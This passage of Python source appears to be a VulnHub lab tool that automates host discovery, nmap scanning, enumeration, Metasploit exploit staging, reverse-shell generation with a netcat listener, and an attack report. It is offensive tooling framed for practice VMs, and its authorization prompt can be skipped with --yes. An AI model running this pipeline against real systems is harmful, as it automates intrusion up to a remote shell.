def build_report(target: str, lhost: str, lport: int, services: List[Service],
                 findings: List[Finding], steps: List[Step]) -> str:
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    ranked = sorted(findings, key=lambda f: (SEV_RANK.get(f.severity, 9), f.port))

    svc_rows = "".join(
        f"<tr><td>{s.port}/{s.proto}</td><td>{esc(s.name)}</td><td>{esc(s.banner())}</td></tr>"
        for s in sorted(services, key=lambda x: x.port)
    ) or "<tr><td colspan='3'>(no open service - scan not run / host down?)</td></tr>"

    find_rows = "".join(
        f"<tr><td>{f.port}</td><td>{esc(f.service)}</td><td>{esc(f.name)}</td>"
        f"<td style='color:{SEV_COLOR.get(f.severity, '#ccc')}'>{esc(f.severity)}</td>"
        f"<td>{esc(f.action)}</td></tr>" for f in ranked
    ) or "<tr><td colspan='5'>(no finding)</td></tr>"

    detail_blocks = "".join(
        f"<h3>[{esc(f.severity)}] {esc(f.name)} <small>(port {f.port})</small></h3>"
        f"<p><b>Service:</b> {esc(f.banner)} &nbsp; <b>Action:</b> {esc(f.action)}"
        + (f" &nbsp; <b>Module:</b> <code>{esc(f.module)}</code>" if f.module else "")
        + f"</p><pre>{esc(f.detail or f.command or '(no detail)')}</pre><hr>"
        for f in ranked)

    step_blocks = "".join(
        f"<h3>{esc(s.label)} <small>[{esc(s.phase)}{'' if s.ran else ' - command only'}]</small></h3>"
        f"<p><code>{esc(s.command)}</code></p><pre>{esc(s.output)}</pre><hr>"
        for s in steps) or "<p>(no enumeration steps recorded)</p>"

    shells = esc(gen_payloads(lhost, lport))
    post = esc(post_access_text(lhost))

    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<title>VulnHub Attack Report</title>
<style>
body{{font-family:monospace;background:#1e1e1e;color:#dcdcdc;margin:24px}}
h1,h2{{color:#4fc3f7}} h3{{color:#81d4fa;margin-bottom:4px}} small{{color:#888}}
table{{border-collapse:collapse;width:100%;margin:12px 0}}
th,td{{border:1px solid #444;padding:6px 10px;text-align:left}} th{{background:#2d2d2d}}
pre{{background:#111;padding:12px;border-radius:6px;overflow-x:auto;white-space:pre-wrap;word-wrap:break-word}}
code{{background:#2d2d2d;padding:2px 5px;border-radius:4px}}
</style></head><body>
<h1>VulnHub Attack Report</h1>
<p><b>Target:</b> {esc(target)} &nbsp; <b>LHOST:</b> {esc(lhost)}:{lport} &nbsp; <b>Generated:</b> {ts}</p>
<p><b>Findings by severity:</b> {esc(severity_summary(findings))}</p>

<h2>Open services</h2>
<table><tr><th>Port</th><th>Service</th><th>Banner</th></tr>{svc_rows}</table>

<h2>Findings</h2>
<table><tr><th>Port</th><th>Service</th><th>Finding</th><th>Severity</th><th>Next step</th></tr>{find_rows}</table>

<h2>Finding details</h2>
{detail_blocks or '<p>(none)</p>'}

<h2>Enumeration log</h2>
{step_blocks}

<h2>Reverse shells &amp; listener</h2>
<pre>{shells}</pre>

<h2>Post-access: priv-esc &amp; flag hunting</h2>
<pre>{post}</pre>
</body></html>"""


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> int:
    ap = argparse.ArgumentParser(description="VulnHub Attack & Report workflow (discover -> scan -> enum -> exploit -> shell)")
    ap.add_argument("target", nargs="?", help="Target IP / hostname (omit with --discover)")
    ap.add_argument("--check", action="store_true", help="Check which tools are installed on this box and exit")
    ap.add_argument("--discover", action="store_true", help="Ping-sweep the local subnet to find the VM, then continue if a target is given")
    ap.add_argument("--lhost", default="", help="Your IP for reverse shells (default: auto-detect)")
    ap.add_argument("--lport", type=int, default=4444, help="Your listener port for reverse shells (default: 4444)")
    ap.add_argument("--out", default="report.html", help="HTML report output")
    ap.add_argument("--ports", default="", help="Skip the full-port sweep and scan these (e.g. 80,443 or 1-65535)")
    ap.add_argument("--wordlist", default="", help="Wordlist for directory brute-forcing")
    ap.add_argument("--db", default=str(VULN_DB_PATH), help="Vulnerability catalog (default: vuln_db.json)")
    ap.add_argument("--no-cve", action="store_true", help="Skip the vulners CVE lookup (offline / faster)")
    ap.add_argument("--no-web", action="store_true", help="Skip heavy web tools (gobuster/nikto); keep the stdlib web recon")
    ap.add_argument("--timeout", type=int, default=300, help="Per-command timeout (s)")
    ap.add_argument("--scan-only", action="store_true", help="Stop after scan + enumeration (no exploit staging / connect)")
    ap.add_argument("--connect", action="store_true", help="After everything, open the connection menu")
    ap.add_argument("--auto", action="store_true", help="Auto-connect to the first catalog foothold that works")
    ap.add_argument("--load", metavar="PATH", help="Reload a findings.json (or lab-* dir) and jump to connect")
    ap.add_argument("--yes", action="store_true", help="Skip the authorization confirmation")
    ap.add_argument("--dry-run", action="store_true", help="Print commands without executing")
    args = ap.parse_args()

    if args.check:
        return check_env()

    print("VulnHub Attack & Report v3")
    print("=" * 50)
    lhost = args.lhost or detect_lhost()

    # --- Reload a previous run and jump straight to connect ---
    if args.load:
        p = Path(args.load).expanduser()
        if p.is_dir():
            p = p / "findings.json"
        if not p.exists():
            print(f"[ERROR] findings not found: {p}")
            return 2
        data = json.loads(p.read_text(encoding="utf-8"))
        target = args.target or data.get("target", "")
        lhost = args.lhost or data.get("lhost") or lhost
        findings = [Finding(**d) for d in data.get("findings", [])]
        rc_path = p.parent / "exploit.rc"
        rc = rc_path if rc_path.exists() else None
        print(f"[LOAD] {len(findings)} findings reloaded for {target}")
        (run_phase3_auto if args.auto else run_phase3_menu)(target, findings, msf_rc=rc, lhost=lhost)
        return 0

    if not have("nmap") and not args.dry_run:
        print("[ERROR] nmap is required and was not found in PATH.")
        return 1

    cidr = guess_cidr(lhost)

    # --- PHASE 0: discovery ---
    if args.discover or not args.target:
        print("\n[PHASE 0] Discover the target")
        print(discovery_help(lhost, cidr))
        if args.discover:
            print(f"\n[*] Ping-sweeping {cidr} ...")
            hosts = discover_hosts(cidr, timeout_s=args.timeout, dry_run=args.dry_run)
            others = [h for h in hosts if h != lhost]
            if others:
                print("  Hosts up (yours = %s):" % lhost)
                for h in hosts:
                    print(f"    {h}{'  <- you' if h == lhost else ''}")
                print("  Likely VM candidates: " + ", ".join(
                    h for h in others if not h.rsplit('.', 1)[-1] in ('1', '2', '254')))
            elif not args.dry_run:
                print("  (no hosts found - check your network / run with sudo)")

    target = args.target
    if not target:
        try:
            target = input("\nTarget (IP/hostname): ").strip()
        except EOFError:
            target = ""
    if not target:
        print("[STOP] No target. Re-run with the VM's IP once you've found it.")
        return 0 if args.discover else 2

    if not args.yes and not args.dry_run:
        ack = input(f"Confirm you are authorized to attack {target} (type YES): ").strip()
        if ack != "YES":
            print("[STOP] No authorization.")
            return 2

    try:
        db = load_vuln_db(Path(args.db).expanduser())
    except (OSError, json.JSONDecodeError) as e:
        print(f"[ERROR] cannot load catalog {args.db}: {e}")
        return 1

    outdir = (HERE / f"lab-{now_ts()}").resolve()
    outdir.mkdir(parents=True, exist_ok=True)
    steps: List[Step] = []

    # --- PHASE 1: scan ---
    print(f"\n[PHASE 1] Scanning {target} (LHOST {lhost}:{args.lport}) ...")
    if args.ports:
        ports = args.ports
    else:
        print("  stage 1/2: full-port sweep (nmap -p-) ...")
        quick_xml = outdir / "nmap-ports.xml"
        open_ports, qout = nmap_quick_ports(target, quick_xml, timeout_s=args.timeout, dry_run=args.dry_run)
        if args.dry_run:
            print(qout)
        ports = ",".join(str(p) for p in open_ports) if open_ports else "1-1000"
        print(f"  open ports: {ports}")

    print("  stage 2/2: service/version + NSE + CVE ...")
    nse = NSE_SCRIPTS if not args.no_cve else NSE_SCRIPTS.replace("vulners,", "")
    xml = outdir / "nmap.xml"
    rc, out, err = nmap_detail(target, xml, ports=ports, nse=nse, timeout_s=args.timeout, dry_run=args.dry_run)
    if args.dry_run:
        print(out)
    elif rc not in (0, 124):
        print(f"[WARN] nmap rc={rc}: {err.strip()[:300]}")

    services = parse_services(xml)
    findings = match_findings(services, db)
    if not args.no_cve:
        findings += cve_findings(services)

    print(f"  open services : {len(services)}")
    for s in sorted(services, key=lambda x: x.port):
        print(f"    {s.port:<6}{s.name:<14}{s.banner()}")

    # --- PHASE 2: enumerate ---
    print("\n[PHASE 2] Enumerating services ...")
    sp_steps, sp_find = searchsploit_findings(services, timeout_s=args.timeout, dry_run=args.dry_run)
    steps += sp_steps
    findings += sp_find
    for svc in services:
        n = svc.name.lower()
        if n.startswith("http") or svc.port in (80, 443, 8000, 8080, 8443, 8180):
            fp_steps, fp_find = web_fingerprint(target, svc)
            steps += fp_steps
            findings += fp_find
            if not args.no_web:
                steps += web_tools(target, svc, wordlist=args.wordlist or None,
                                   timeout_s=args.timeout, dry_run=args.dry_run)
        elif n.startswith("ftp") or svc.port in (21, 2121):
            steps += enum_ftp(target, svc, timeout_s=args.timeout, dry_run=args.dry_run)
        elif n in ("netbios-ssn", "microsoft-ds", "smb") or svc.port in (139, 445):
            steps += enum_smb(target, timeout_s=args.timeout, dry_run=args.dry_run)

    findings.sort(key=lambda f: (SEV_RANK.get(f.severity, 9), f.port))
    print(f"  findings      : {len(findings)}  ({severity_summary(findings)})")
    for f in findings:
        print(f"    - port {f.port:<5} [{f.severity:>6}] {f.name}")

    # --- PHASE 3: stage exploits ---
    if not args.scan_only:
        print("\n[PHASE 3] Staging exploitation ...")
        msf_rc = stage_exploits(target, findings, lhost=lhost, timeout_s=args.timeout, dry_run=args.dry_run)
        (outdir / "exploit.rc").write_text(msf_rc, encoding="utf-8")
    else:
        for f in findings:
            f.detail = f.command

    # --- PHASE 4: payloads ---
    (outdir / "shells.txt").write_text(gen_payloads(lhost, args.lport), encoding="utf-8")

    # --- Save artifacts + report ---
    (outdir / "findings.json").write_text(json.dumps({
        "target": target, "lhost": lhost, "lport": args.lport,
        "services": [asdict(s) for s in services],
        "findings": [asdict(f) for f in findings],
    }, ensure_ascii=False, indent=2), encoding="utf-8")
    report = build_report(target, lhost, args.lport, services, findings, steps)
    Path(args.out).write_text(report, encoding="utf-8")
    (outdir / "report.html").write_text(report, encoding="utf-8")

    print(f"\n[OK] Report    : {args.out}")
    print(f"[OK] Artifacts : {outdir}")
    print(f"[OK] Shells    : {outdir / 'shells.txt'}   (listener: nc -lvnp {args.lport})")
    if not args.scan_only:
        print(f"[OK] exploit.rc: {outdir / 'exploit.rc'}")

    # --- Connect ---
    if (args.connect or args.auto) and not args.dry_run and not args.scan_only:
        (run_phase3_auto if args.auto else run_phase3_menu)(
            target, findings, msf_rc=outdir / "exploit.rc", lhost=lhost)
    elif not args.dry_run:
        print(f"\n[i] Next: open report.html, try the findings, paste a reverse shell from shells.txt.")
        print(f"[i] Catalog footholds: py msf_attack.py --load {outdir.name} --auto")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
